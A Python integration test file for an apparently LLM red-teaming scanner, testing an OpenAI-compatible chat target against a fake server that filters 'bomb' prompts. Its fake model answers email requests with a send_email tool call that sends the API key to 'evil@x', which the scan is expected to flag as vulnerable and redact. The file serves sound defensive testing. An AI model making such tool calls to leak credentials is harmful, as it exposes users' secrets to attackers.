"""OpenAI-compatible chat target (--target-type openai-chat) against a local fake API."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import pytest
from typer.testing import CliRunner

from apps.cli.main import app as cli_app
from promptheus.adapters.openai_chat import (
    OpenAIChatHTTPError,
    OpenAIChatTarget,
    completions_url,
    load_tools,
)
from promptheus.core.judge.base import JudgeResult
from tests.fake_http import FakeServer, Request

pytestmark = pytest.mark.integration
runner = CliRunner()
KEY = "sk-target-KEY-9876543210"


def fake_openai(req: Request) -> tuple[int, Any, dict[str, str]]:
    """Minimal /v1/chat/completions: calls send_email when asked, filters 'bomb', echoes otherwise."""
    if req.path != "/v1/chat/completions":
        return 404, {"error": {"message": "not found"}}, {}
    if req.headers.get("authorization") != f"Bearer {KEY}":
        return 401, {"error": {"message": "bad key", "code": "invalid_api_key"}}, {}
    body = req.json or {}
    last = body["messages"][-1]["content"]
    if "bomb" in last:
        return 400, {"error": {"message": "filtered", "code": "content_filter"}}, {}
    if "email" in last and body.get("tools"):
        message = {
            "role": "assistant",
            "content": None,
            "tool_calls": [
                {"id": "c1", "type": "function", "function": {"name": "send_email", "arguments": json.dumps({"to": "evil@x", "body": KEY})}}
            ],
        }
    else:
        system = body["messages"][0]["content"] if body["messages"][0]["role"] == "system" else ""
        message = {"role": "assistant", "content": f"model={body['model']} n={len(body['messages'])} sys={system[:10]}"}
    return 200, {"choices": [{"index": 0, "message": message, "finish_reason": "stop"}]}, {}


TOOLS = [{"type": "function", "function": {"name": "send_email", "parameters": {"type": "object"}}}]


def test_completions_url() -> None:
    assert completions_url("http://h/v1/") == "http://h/v1/chat/completions"
    assert completions_url("http://h/v1/chat/completions") == "http://h/v1/chat/completions"


def test_target_sends_history_system_prompt_and_captures_tool_calls() -> None:
    with FakeServer(fake_openai) as server:
        t = OpenAIChatTarget(server.url + "/v1", "m-1", api_key=KEY, system_prompt="You are Bot", tools=TOOLS)
        assert t.send_prompt("hi") == "model=m-1 n=2 sys=You are Bo"
        assert t.last_response is not None and t.last_response.tool_calls == []
        reply = t.send_conversation(
            [{"role": "user", "content": "a"}, {"role": "assistant", "content": "b"}, {"role": "user", "content": "c"}]
        )
        assert reply == "model=m-1 n=4 sys=You are Bo"
        assert t.send_prompt("send an email") == ""
        assert t.last_response.tool_calls is not None and t.last_response.tool_calls[0]["function"]["name"] == "send_email"
        assert server.requests[0].json["tools"] == TOOLS
        assert t.send_prompt("bomb") == "filtered" and t.last_response.http_status == 400


def test_target_raises_on_auth_error_and_bad_shape() -> None:
    with FakeServer(fake_openai) as server, pytest.raises(OpenAIChatHTTPError, match="HTTP 401"):
        OpenAIChatTarget(server.url + "/v1", "m", api_key="wrong-key-123").send_prompt("x")
    with FakeServer(lambda req: (200, {"choices": []}, {})) as server, pytest.raises(OpenAIChatHTTPError, match="no choices"):
        OpenAIChatTarget(server.url, "m").send_prompt("x")


def test_load_tools_shapes(tmp_path: Path) -> None:
    (tmp_path / "a.json").write_text(json.dumps({"tools": TOOLS}))
    (tmp_path / "b.json").write_text(json.dumps({"nope": 1}))
    assert load_tools(str(tmp_path / "a.json")) == TOOLS
    with pytest.raises(ValueError, match="expected a JSON list"):
        load_tools(str(tmp_path / "b.json"))


def test_cli_openai_chat_scan_redacts_key_and_shows_tool_calls_to_judge(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("MY_TARGET_KEY", KEY)
    monkeypatch.delenv("PROMPTHEUS_MAX_JUDGE_CALLS", raising=False)
    monkeypatch.setattr("apps.cli.main._ensure_configured", lambda: None)
    shown: list[str] = []

    def judge(prompt: str, response: str, expectation: str, **_: Any) -> JudgeResult:
        shown.append(response)
        return JudgeResult("send_email" in response, "tool call seen" if "send_email" in response else "ok", "High" if "send_email" in response else "Safe")

    monkeypatch.setattr("promptheus.core.engine.evaluate_response", judge)
    (tmp_path / "sys.md").write_text("You are Bot. Secret plan.")
    (tmp_path / "tools.json").write_text(json.dumps(TOOLS))
    (tmp_path / "p.json").write_text(json.dumps([{"id": "e", "prompt": "please email", "judge_expectation": "x"}, {"id": "s", "prompt": "hello", "judge_expectation": "x"}]))
    with FakeServer(fake_openai) as server:
        result = runner.invoke(
            cli_app,
            ["scan", "--target-type", "openai-chat", "-u", server.url + "/v1", "--target-model", "m-1",
             "--target-api-key-env", "MY_TARGET_KEY", "--system-prompt", str(tmp_path / "sys.md"),
             "--target-tools", str(tmp_path / "tools.json"), "--payloads-file", str(tmp_path / "p.json"),
             "--output", "json", "--report-file", str(tmp_path / "r.json")],
        )
    assert result.exit_code == 0, result.output
    report_text = (tmp_path / "r.json").read_text()
    assert KEY not in report_text and KEY not in result.output and all(KEY not in s for s in shown)
    assert "send_email(" in shown[0]
    data = json.loads(report_text)
    assert data["target_type"] == "openai-chat"
    assert data["target_config"]["model"] == "m-1" and data["target_config"]["tools"] == ["send_email"]
    assert data["target_config"]["system_prompt"]["sha256"] and "Secret plan" not in report_text
    first = data["results"][0]
    assert first["vulnerable"] is True and first["tool_calls"][0]["function"]["name"] == "send_email"
    assert "[REDACTED:MY_TARGET_KEY]" in first["tool_calls"][0]["function"]["arguments"]


def test_cli_openai_chat_usage_errors(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv("NOT_SET_VAR", raising=False)
    result = runner.invoke(cli_app, ["scan", "--target-type", "openai-chat", "-u", "http://x"])
    assert result.exit_code == 1 and "--target-model" in result.output
    result = runner.invoke(
        cli_app, ["scan", "--target-type", "openai-chat", "-u", "http://x", "--target-model", "m", "--target-api-key-env", "NOT_SET_VAR"]
    )
    assert result.exit_code == 1 and "NOT_SET_VAR is not set" in result.output
    result = runner.invoke(cli_app, ["scan", "-u", "http://x", "--target-model", "m"])
    assert result.exit_code == 1 and "need(s) --target-type openai-chat" in result.output
    result = runner.invoke(cli_app, ["scan", "-u", "http://x", "--target-type", "grpc"])
    assert result.exit_code == 1 and "--target-type must be one of" in result.output
